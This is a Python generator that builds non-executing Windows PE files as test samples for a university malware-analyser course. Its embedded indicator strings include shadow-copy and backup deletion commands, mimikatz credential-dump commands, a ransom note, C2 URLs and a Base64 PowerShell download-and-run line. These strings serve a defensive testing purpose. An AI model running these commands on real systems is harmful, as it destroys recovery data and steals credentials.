"""
generate_test_samples.py
Strathmore University — CNS 3104 — PE Threat Analyser

Generates four safe, non-executing PE32 files for academic demonstration.
Each file has a REAL import directory table (so pefile reads the APIs)
and intact embedded strings (so the string extractor fires correctly).

These files CANNOT execute — they have no runnable code.
"""

import struct, os, hashlib, time, re

OUTPUT = "test_samples"
os.makedirs(OUTPUT, exist_ok=True)

# ── PE builder with real Import Directory Table ───────────────────────────────

def make_pe(dll_imports, extra_strings=None,
            timestamp=None, mitigations=True, section_name=".text"):
    """
    Build a valid PE32 with a real Import Directory Table.

    dll_imports   : dict  {dll_name: [api_name, ...]}
    extra_strings : list  [str, ...]   embedded in raw data
    timestamp     : int   compile timestamp (0 or 1 = anomaly)
    mitigations   : bool  ASLR/DEP/CFG flags
    """
    if timestamp is None:
        timestamp = int(time.time())
    if extra_strings is None:
        extra_strings = []

    FILE_ALIGN  = 0x200
    SEC_ALIGN   = 0x1000
    IMAGE_BASE  = 0x00400000
    HDR_SIZE    = 0x400          # headers padded to 1 KB

    dll_chars = (0x0040 | 0x0100 | 0x4000) if mitigations else 0x0000

    # ── Build import section content ──────────────────────────────────────
    # Layout (all within the .idata virtual address space):
    #   [Import Directory Table]  — one IMAGE_IMPORT_DESCRIPTOR per DLL + null terminator
    #   [INT arrays]              — one null-terminated array of RVAs per DLL
    #   [IAT arrays]              — mirrors of INT arrays
    #   [Hint/Name entries]       — 2-byte hint + null-terminated function name
    #   [DLL name strings]        — null-terminated DLL names

    dlls = list(dll_imports.items())
    n_dlls = len(dlls)

    # Size of IMAGE_IMPORT_DESCRIPTOR = 20 bytes; +1 for null terminator
    IID_SIZE   = 20
    iid_table_size = IID_SIZE * (n_dlls + 1)

    # Pre-calculate sizes for each DLL's INT/IAT arrays
    # Each entry = 4 bytes (IMAGE_THUNK_DATA32), terminated by null DWORD
    per_dll_thunk_size = []
    for _, apis in dlls:
        per_dll_thunk_size.append((len(apis) + 1) * 4)

    total_int_size = sum(per_dll_thunk_size)
    total_iat_size = total_int_size    # IAT mirrors INT

    # Hint/Name table: each entry = 2-byte hint + name + null + pad to 2-byte align
    hn_entries = []   # list of (offset_in_hn, bytes)
    hn_data    = b""
    # Collect all (dll_idx, api_idx, api_name) in order
    all_apis = []
    for dll_idx, (dll_name, apis) in enumerate(dlls):
        for api_name in apis:
            all_apis.append((dll_idx, api_name))

    hn_offsets = {}   # (dll_idx, api_name) -> offset in hn_data
    for dll_idx, api_name in all_apis:
        off = len(hn_data)
        hn_offsets[(dll_idx, api_name)] = off
        entry = struct.pack("<H", 0) + api_name.encode("ascii") + b"\x00"
        if len(entry) % 2 != 0:
            entry += b"\x00"
        hn_data += entry

    # DLL name strings
    dll_name_offsets = {}
    dll_name_data    = b""
    for dll_idx, (dll_name, _) in enumerate(dlls):
        dll_name_offsets[dll_idx] = len(dll_name_data)
        dll_name_data += dll_name.encode("ascii") + b"\x00"

    # Extra embedded strings (indicators, ransom notes, etc.)
    extra_data = b""
    for s in extra_strings:
        extra_data += s.encode("ascii", errors="replace") + b"\x00"
    # Pad to 4-byte boundary
    while len(extra_data) % 4 != 0:
        extra_data += b"\x00"

    # ── Calculate offsets within the section ─────────────────────────────
    off_iid    = 0
    off_int    = off_iid + iid_table_size
    off_iat    = off_int + total_int_size
    off_hn     = off_iat + total_iat_size
    off_dlln   = off_hn  + len(hn_data)
    off_extra  = off_dlln + len(dll_name_data)
    section_raw_size = off_extra + len(extra_data)

    # Pad section to FILE_ALIGN
    section_raw_size_aligned = (
        (section_raw_size + FILE_ALIGN - 1) // FILE_ALIGN) * FILE_ALIGN

    # ── Virtual addresses ─────────────────────────────────────────────────
    sec_virt_addr  = SEC_ALIGN    # section starts at first virtual page
    import_dir_rva = sec_virt_addr + off_iid
    iat_rva        = sec_virt_addr + off_iat
    iat_size       = total_iat_size

    size_of_image = sec_virt_addr + max(section_raw_size_aligned, SEC_ALIGN)

    # ── Build section content byte by byte ───────────────────────────────
    sec = bytearray(section_raw_size_aligned)

    # INT thunk offset tracker
    int_off = off_int
    iat_off = off_iat

    # Write IMAGE_IMPORT_DESCRIPTORs
    for dll_idx, (dll_name, apis) in enumerate(dlls):
        iid_off    = off_iid + dll_idx * IID_SIZE
        int_rva    = sec_virt_addr + int_off
        iat_rva_d  = sec_virt_addr + iat_off
        dll_name_rva = sec_virt_addr + off_dlln + dll_name_offsets[dll_idx]

        # Write INT entries
        for api_name in apis:
            hn_rva = sec_virt_addr + off_hn + hn_offsets[(dll_idx, api_name)]
            struct.pack_into("<I", sec, int_off, hn_rva)
            struct.pack_into("<I", sec, iat_off, hn_rva)
            int_off += 4
            iat_off += 4
        # Null terminator
        struct.pack_into("<I", sec, int_off, 0)
        struct.pack_into("<I", sec, iat_off, 0)
        int_off += 4
        iat_off += 4

        # IMAGE_IMPORT_DESCRIPTOR: OriginalFirstThunk, TimeDateStamp, ForwarderChain, Name, FirstThunk
        struct.pack_into("<IIIII", sec, iid_off,
            int_rva, 0, 0, dll_name_rva, iat_rva_d)

    # Null IMAGE_IMPORT_DESCRIPTOR at end
    struct.pack_into("<IIIII", sec, off_iid + n_dlls * IID_SIZE, 0, 0, 0, 0, 0)

    # Write Hint/Name table
    sec[off_hn : off_hn + len(hn_data)] = hn_data

    # Write DLL names
    sec[off_dlln : off_dlln + len(dll_name_data)] = dll_name_data

    # Write extra strings
    sec[off_extra : off_extra + len(extra_data)] = extra_data

    section_data = bytes(sec)

    # ── DOS header ────────────────────────────────────────────────────────
    dos = bytearray(64)
    struct.pack_into("<H", dos, 0,  0x5A4D)   # MZ
    struct.pack_into("<H", dos, 60, 0x0040)   # e_lfanew

    # ── COFF header ───────────────────────────────────────────────────────
    coff = struct.pack("<HHIIIHH",
        0x014C,       # x86
        1,            # NumberOfSections
        timestamp,
        0, 0,
        0xE0,         # SizeOfOptionalHeader = 224
        0x0102        # Characteristics
    )

    # ── Optional header PE32 — verified 30 fields, 96 bytes ───────────────
    opt = struct.pack("<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x010B,                    # Magic
        14, 0,                     # Linker
        0,                         # SizeOfCode
        section_raw_size_aligned,  # SizeOfInitializedData
        0,                         # SizeOfUninitializedData
        0,                         # AddressOfEntryPoint (0 = no entry)
        0,                         # BaseOfCode
        sec_virt_addr,             # BaseOfData
        IMAGE_BASE,
        SEC_ALIGN,
        FILE_ALIGN,
        6, 0, 0, 0, 6, 0,
        0,
        size_of_image,
        HDR_SIZE,
        0,                         # CheckSum
        2,                         # Subsystem: GUI
        dll_chars,
        0x100000, 0x1000,
        0x100000, 0x1000,
        0, 16
    )

    # ── Data directories — only import table (entry 1) ────────────────────
    data_dirs = bytearray(16 * 8)
    # Entry 1 = Import Table
    struct.pack_into("<II", data_dirs, 1 * 8, import_dir_rva, iid_table_size)
    # Entry 12 = IAT
    struct.pack_into("<II", data_dirs, 12 * 8, sec_virt_addr + off_iat, iat_size)

    # ── Section header ────────────────────────────────────────────────────
    sec_name = section_name.encode("ascii")[:8].ljust(8, b"\x00")
    sec_hdr  = struct.pack("<8sIIIIIIHHI",
        sec_name,
        section_raw_size,           # VirtualSize
        sec_virt_addr,              # VirtualAddress
        section_raw_size_aligned,   # SizeOfRawData
        HDR_SIZE,                   # PointerToRawData
        0, 0, 0, 0,
        0xC0000040                  # readable + writable + initialized data
    )

    # ── Assemble ──────────────────────────────────────────────────────────
    header = bytes(dos) + b"PE\x00\x00" + coff + opt + bytes(data_dirs) + sec_hdr
    header = header.ljust(HDR_SIZE, b"\x00")
    return header + section_data


# ── Sample definitions ────────────────────────────────────────────────────────

def make_clean():
    """
    Normal Windows application.
    Standard APIs, ASLR+DEP+CFG enabled, no suspicious strings.
    Expected: Score 0-15  |  Verdict: LIKELY BENIGN / CLEAN
    """
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "ReadFile", "WriteFile", "CloseHandle",
                "GetLastError", "ExitProcess", "GetModuleFileNameA",
                "HeapAlloc", "HeapFree", "GetProcessHeap",
                "GetCommandLineA", "LocalAlloc", "LocalFree",
                "SetFilePointer", "GetFileSize"
            ],
            "user32.dll": [
                "MessageBoxA", "GetWindowTextA", "FindWindowA",
                "ShowWindow", "UpdateWindow", "DefWindowProcA"
            ],
            "advapi32.dll": [
                "RegOpenKeyExA", "RegQueryValueExA", "RegCloseKey"
            ]
        },
        extra_strings=[
            "Hello, World!",
            "Application started successfully.",
            "Version 1.0.0",
            "Copyright 2024 Strathmore University",
            "C:\\Users\\User\\Documents\\output.txt",
            "Unable to open file.",
            "Operation completed."
        ],
        mitigations=True
    )


def make_suspicious():
    """
    Suspicious file with network + registry persistence + evasion APIs.
    No mitigations. Some suspicious strings.
    Expected: Score 45-60  |  Verdict: SUSPICIOUS
    """
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "ReadFile", "CloseHandle",
                "GetTempPathA", "GetTempFileNameA",
                "IsDebuggerPresent", "GetTickCount", "Sleep",
                "CreateProcessA", "WaitForSingleObject",
                "VirtualAlloc", "VirtualProtect",
                "LoadLibraryA", "GetProcAddress"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA", "RegOpenKeyExA",
                "RegDeleteValueA", "RegCloseKey"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect",
                "send", "recv", "closesocket", "WSACleanup"
            ],
            "shell32.dll": [
                "ShellExecuteA"
            ]
        },
        extra_strings=[
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "C:\\Windows\\Temp\\update.exe",
            "C:\\Windows\\System32\\svchost.exe",
            "http://192.168.1.100/update",
            "http://10.0.0.1/payload",
            "cmd.exe /c net user",
            "cmd.exe /c ipconfig /all",
            "taskkill /f /im",
            "User-Agent: Mozilla/5.0"
        ],
        mitigations=False
    )


def make_ransomware():
    """
    Ransomware indicator file.
    Crypto APIs, file deletion, ransom strings, shadow copy deletion,
    onion address, BTC address, zeroed timestamp.
    Expected: Score 75-90  |  Verdict: CRITICAL  |  Type: Ransomware
    """
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "ReadFile", "CloseHandle",
                "DeleteFileA", "MoveFileA", "MoveFileExA",
                "SetFileAttributesA", "GetFileAttributesA",
                "FindFirstFileA", "FindNextFileA", "FindClose",
                "GetLogicalDrives", "GetDriveTypeA",
                "CreateThread", "WaitForSingleObject",
                "IsDebuggerPresent", "GetTickCount", "Sleep",
                "VirtualAlloc", "VirtualProtect",
                "WinExec"
            ],
            "advapi32.dll": [
                "CryptAcquireContextA", "CryptGenKey", "CryptEncrypt",
                "CryptDecrypt", "CryptHashData", "CryptDeriveKey",
                "CryptExportKey", "CryptImportKey", "CryptDestroyKey",
                "CryptCreateHash", "CryptDestroyHash",
                "RegSetValueExA", "RegCreateKeyExA",
                "RegOpenKeyExA", "RegCloseKey"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect",
                "send", "recv", "closesocket"
            ],
            "shell32.dll": [
                "ShellExecuteA"
            ]
        },
        extra_strings=[
            # Ransom note
            "YOUR FILES HAVE BEEN ENCRYPTED",
            "All your documents, photos, databases and other important files",
            "have been encrypted with RSA-2048 and AES-256.",
            "The only way to recover your files is to buy the decryption key.",
            "Send 0.5 BTC to the following address:",
            "1BoatSLRHtKNngkdXEeobR76b53LETtpyT",
            "You have 72 hours to pay or your files will be permanently deleted.",
            "Contact: decrypt-help@protonmail.com",
            # System commands (triggers shell command detector)
            "vssadmin delete shadows /all /quiet",
            "bcdedit /set {default} recoveryenabled No",
            "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
            "wbadmin delete catalog -quiet",
            "wmic shadowcopy delete",
            # C2 / payment
            "http://decrypt-payment-portal.onion/pay",
            "http://ransom-tracker.onion/checkin",
            # Targeted file extensions
            ".doc .docx .xls .xlsx .pdf .jpg .png .zip .rar .mp4 .sql .mdb",
            # Registry persistence
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\WinUpdate32",
            "C:\\Windows\\Temp\\README_TO_DECRYPT.txt",
            "C:\\Windows\\Temp\\enc_key.bin",
            # Encoded command (triggers Base64 detector)
            "powershell -encodedCommand cABvAHcAZQByAHMAaABlAGwAbAAgAC0AZQB"
            "uAGMAbwBkAGUAZABDAG8AbQBtAGEAbgBkACAAUwB0AGEAcgB0AC0AUAByAG8A"
            "YwBlAHMAcwAgAC0ARgBpAGwAZQBQAGEAdABoACAAJABlAG4AdgA6AFQARQBN"
            "AFAAXAB1AHAAZABhAHQAZQAuAGUAeABlAA=="
        ],
        timestamp=0,          # Zeroed timestamp — anomaly flag
        mitigations=False
    )


def make_trojan():
    """
    Trojan/RAT indicator file.
    Process injection, keylogging, C2, credential theft, anti-analysis.
    Expected: Score 70-85  |  Verdict: HIGH/CRITICAL  |  Type: Trojan/Backdoor RAT
    """
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "OpenProcess", "VirtualAllocEx", "WriteProcessMemory",
                "CreateRemoteThread", "ReadProcessMemory",
                "VirtualAlloc", "VirtualProtect", "VirtualFree",
                "LoadLibraryA", "LoadLibraryW", "GetProcAddress",
                "CreateProcessA", "CreateProcessW",
                "WaitForSingleObject", "CreateThread",
                "IsDebuggerPresent", "GetTickCount",
                "QueryPerformanceCounter", "Sleep",
                "GetComputerNameA", "GetSystemInfo",
                "GetTempPathA", "WinExec"
            ],
            "user32.dll": [
                "SetWindowsHookExA", "SetWindowsHookExW",
                "GetAsyncKeyState", "GetKeyState",
                "CallNextHookEx", "UnhookWindowsHookEx",
                "GetForegroundWindow", "GetWindowTextA",
                "GetClipboardData", "OpenClipboard", "CloseClipboard",
                "EmptyClipboard", "SetClipboardData"
            ],
            "advapi32.dll": [
                "OpenProcessToken", "LookupPrivilegeValueA",
                "AdjustTokenPrivileges", "ImpersonateLoggedOnUser",
                "RegSetValueExA", "RegCreateKeyExA", "RegOpenKeyExA",
                "OpenSCManagerA", "CreateServiceA", "StartServiceA",
                "GetUserNameA",
                "IsDebuggerPresent", "CheckRemoteDebuggerPresent"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect", "bind",
                "send", "recv", "WSASend", "WSARecv",
                "closesocket", "WSACleanup"
            ],
            "wininet.dll": [
                "InternetOpenA", "InternetConnectA",
                "HttpOpenRequestA", "HttpSendRequestA",
                "InternetReadFile", "InternetCloseHandle"
            ],
            "ntdll.dll": [
                "NtQueryInformationProcess", "NtCreateThreadEx",
                "NtUnmapViewOfSection", "RtlCreateUserThread"
            ]
        },
        extra_strings=[
            # C2 communication
            "http://command-control.attacker.net/gate.php",
            "http://185.220.101.45/panel/upload.php",
            "POST /exfil HTTP/1.1",
            "Authorization: Bearer ",
            "User-Agent: Windows-Update-Agent/1.0",
            # Recon commands
            "cmd.exe /c systeminfo",
            "cmd.exe /c ipconfig /all",
            "cmd.exe /c net user",
            "cmd.exe /c tasklist /v",
            "cmd.exe /c whoami /all",
            "cmd.exe /c netstat -an",
            # Keylog output path
            "C:\\Windows\\Temp\\~keylog.dat",
            "C:\\Windows\\Temp\\~clip.dat",
            "KEYLOG_START",
            "CLIPBOARD_DATA:",
            # Credential theft (triggers blacklist)
            "mimikatz",
            "sekurlsa::logonpasswords",
            "lsadump::sam",
            "privilege::debug",
            # Anti-sandbox strings
            "SANDBOXIE", "VIRTUALBOX", "VMWARE",
            "WIRESHARK", "OLLYDBG", "PROCESSHACKER",
            # Persistence
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Svchost32",
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
            # Onion address (C2 backup)
            "http://trojan-c2-backup.onion/gate",
            # Long Base64 (triggers detector)
            "cG93ZXJzaGVsbCAtTm9Qcm9maWxlIC1Ob25JbnRlcmFjdGl2ZSAtV2luZG93"
            "U3R5bGUgSGlkZGVuIC1FbmNvZGVkQ29tbWFuZCBJRVgoKE5ldy1PYmplY3Qg"
            "TmV0LldlYkNsaWVudCkuRG93bmxvYWRTdHJpbmcoJ2h0dHA6Ly9ldmlsLmNv"
            "bS9wYXlsb2FkLnBzMScpKQ=="
        ],
        timestamp=1,          # Timestamp = 1 — anomaly flag
        mitigations=False
    )


def main():
    # All sample definitions — ordered by expected severity score
    SAMPLES = [
        ("clean_sample.exe",                make_clean,
         "Expected score:  0-15   Verdict: LIKELY BENIGN"),
        ("adware_sample.exe",               make_adware,
         "Expected score: 10-25   Verdict: CLEAN/LOW — Adware/PUP"),
        ("dropper_sample.exe",              make_dropper,
         "Expected score: 30-45   Verdict: LOW/SUSPICIOUS — Dropper"),
        ("worm_sample.exe",                 make_worm,
         "Expected score: 35-50   Verdict: LOW/SUSPICIOUS — Worm"),
        ("suspicious_sample.exe",           make_suspicious,
         "Expected score: 45-60   Verdict: SUSPICIOUS"),
        ("spyware_sample.exe",              make_spyware,
         "Expected score: 50-65   Verdict: SUSPICIOUS/HIGH — Spyware"),
        ("malicious_ransomware_sample.exe", make_ransomware,
         "Expected score: 60-75   Verdict: HIGH/CRITICAL — Ransomware"),
        ("malicious_trojan_sample.exe",     make_trojan,
         "Expected score: 75-90   Verdict: CRITICAL — Trojan/RAT"),
    ]

    print("=" * 64)
    print("  PE Threat Analyser — Test Sample Generator")
    print("  Strathmore University  |  CNS 3104")
    print("=" * 64)
    print()

    for filename, generator, expected in SAMPLES:
        data = generator()
        path = os.path.join(OUTPUT, filename)
        with open(path, "wb") as f:
            f.write(data)

        sha256  = hashlib.sha256(data).hexdigest()
        pe_off  = struct.unpack_from("<I", data, 60)[0]
        mz_ok   = data[:2] == b"MZ"
        pe_ok   = data[pe_off:pe_off+4] == b"PE\x00\x00"
        machine = struct.unpack_from("<H", data, pe_off+4)[0]
        ts      = struct.unpack_from("<I", data, pe_off+8)[0]

        # Count import-like strings visible in binary
        strings = [m.group().decode("ascii")
                   for m in re.finditer(b"[\x20-\x7E]{6,}", data)]
        api_count = sum(1 for s in strings if s[0].isupper() and
                        any(k in s for k in ["File","Process","Crypt","Hook",
                                             "Registry","Socket","Alloc"]))

        ok = mz_ok and pe_ok and machine == 0x014C
        print(f"  {'OK' if ok else 'FAIL'}  {filename}")
        print(f"        {expected}")
        print(f"        Size      : {len(data):,} bytes")
        print(f"        Sections  : 1 (.idata)")
        print(f"        Timestamp : {ts}"
              f"{'  ← ANOMALY' if ts in (0,1) else ''}")
        print(f"        Strings   : {len(strings)} extracted "
              f"| API-like: {api_count}")
        print(f"        SHA256    : {sha256[:44]}...")
        print()

    print("=" * 64)
    print(f"  Saved to:  ./{OUTPUT}/")
    print()
    print("  NOTE: These files contain a real Import Directory Table")
    print("  so pefile correctly reads all API names. They have no")
    print("  executable code and CANNOT run or cause any harm.")
    print("=" * 64)


# ── SAMPLE 5: WORM ───────────────────────────────────────────────────────────
# Self-replication via network shares and removable drives.
# Expected: Score 35-50  |  Verdict: LOW/SUSPICIOUS

def make_worm():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "CopyFileA", "CopyFileExA",
                "GetLogicalDrives", "GetDriveTypeA",
                "FindFirstFileA", "FindNextFileA", "FindClose",
                "GetTempPathA", "GetModuleFileNameA",
                "IsDebuggerPresent", "GetTickCount", "Sleep"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA", "RegOpenKeyExA"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect", "bind",
                "listen", "accept", "send", "recv",
                "gethostbyname", "getaddrinfo", "closesocket"
            ],
            "mpr.dll": [
                "WNetOpenEnumA", "WNetEnumResourceA",
                "WNetCloseEnum", "WNetAddConnection2A"
            ],
            "netapi32.dll": [
                "NetShareEnum", "NetUserEnum", "NetApiBufferFree"
            ]
        },
        extra_strings=[
            "autorun.inf",
            "\\\\%s\\IPC$",
            "\\\\%s\\ADMIN$",
            "\\\\%s\\C$",
            "RECYCLER\\S-1-5-21",
            "copy /y \"%s\" \"%s\"",
            "http://malware-update.dyndns.org/update",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "cmd.exe /c net view",
            "cmd.exe /c net use"
        ],
        mitigations=False
    )


# ── SAMPLE 6: SPYWARE / KEYLOGGER ────────────────────────────────────────────
# Keylogging, clipboard theft, screenshot capture.
# Expected: Score 50-65  |  Verdict: SUSPICIOUS/HIGH

def make_spyware():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "AppendFileA",
                "GetTempPathA", "GetSystemDirectoryA",
                "LoadLibraryA", "GetProcAddress",
                "CreateThread", "Sleep", "GetTickCount"
            ],
            "user32.dll": [
                "SetWindowsHookExA", "SetWindowsHookExW",
                "GetAsyncKeyState", "GetKeyState", "GetKeyboardState",
                "CallNextHookEx", "UnhookWindowsHookEx",
                "GetForegroundWindow", "GetWindowTextA",
                "GetClipboardData", "OpenClipboard", "CloseClipboard",
                "GetDC", "ReleaseDC", "BitBlt",
                "CreateCompatibleDC", "CreateCompatibleBitmap",
                "SelectObject", "DeleteObject", "DeleteDC"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA",
                "RegOpenKeyExA", "RegCloseKey",
                "GetUserNameA"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect", "send", "recv"
            ],
            "gdi32.dll": [
                "BitBlt", "CreateCompatibleBitmap",
                "SelectObject", "GetDIBits"
            ]
        },
        extra_strings=[
            "C:\\Windows\\Temp\\~keys.log",
            "C:\\Windows\\Temp\\~screen.bmp",
            "C:\\Windows\\Temp\\~clip.txt",
            "KEYLOG_BEGIN",
            "SCREENSHOT_CAPTURED",
            "CLIPBOARD_ENTRY:",
            "http://exfil-collector.net/upload.php",
            "POST /keylog HTTP/1.1",
            "User-Agent: Mozilla/5.0",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHelper"
        ],
        mitigations=False
    )


# ── SAMPLE 7: DROPPER / LOADER ────────────────────────────────────────────────
# Downloads and executes a second-stage payload.
# Expected: Score 30-45  |  Verdict: LOW/SUSPICIOUS

def make_dropper():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "CloseHandle",
                "GetTempPathA", "GetTempFileNameA",
                "CreateProcessA", "WaitForSingleObject",
                "DeleteFileA", "MoveFileA",
                "VirtualAlloc", "VirtualProtect",
                "LoadLibraryA", "GetProcAddress",
                "Sleep", "ExitProcess"
            ],
            "urlmon.dll": [
                "URLDownloadToFileA", "URLDownloadToCacheFileA"
            ],
            "wininet.dll": [
                "InternetOpenA", "InternetOpenUrlA",
                "InternetReadFile", "InternetCloseHandle"
            ],
            "shell32.dll": [
                "ShellExecuteA", "ShellExecuteExA"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA"
            ]
        },
        extra_strings=[
            "http://payload-server.ru/stage2.exe",
            "http://backup-cdn.info/update.bin",
            "C:\\Windows\\Temp\\svcupdate.exe",
            "C:\\Users\\Public\\mshelper.exe",
            "cmd.exe /c start /b",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\WinHelper",
            "Downloading update, please wait...",
            "Installation complete."
        ],
        mitigations=False
    )


# ── SAMPLE 8: ADWARE / PUP ───────────────────────────────────────────────────
# Displays ads, modifies browser settings, minimal harm.
# Expected: Score 10-25  |  Verdict: CLEAN/LOW

def make_adware():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "ReadFile", "WriteFile", "CloseHandle",
                "GetModuleFileNameA", "LoadLibraryA", "GetProcAddress",
                "CreateProcessA", "Sleep"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA",
                "RegOpenKeyExA", "RegCloseKey"
            ],
            "wininet.dll": [
                "InternetOpenA", "InternetOpenUrlA",
                "InternetReadFile", "InternetCloseHandle"
            ],
            "shell32.dll": [
                "ShellExecuteA"
            ],
            "user32.dll": [
                "MessageBoxA", "ShowWindow"
            ]
        },
        extra_strings=[
            "http://ads.tracking-network.com/banner",
            "http://offers.deals-portal.net/install",
            "SOFTWARE\\Microsoft\\Internet Explorer\\Main",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\BrowserHelper",
            "Your computer may be at risk! Click here.",
            "Special offer - limited time only!",
            "Search powered by BestDeals(TM)",
            "http://homepage.newoffers.net"
        ],
        mitigations=True
    )



if __name__ == "__main__":
    main()
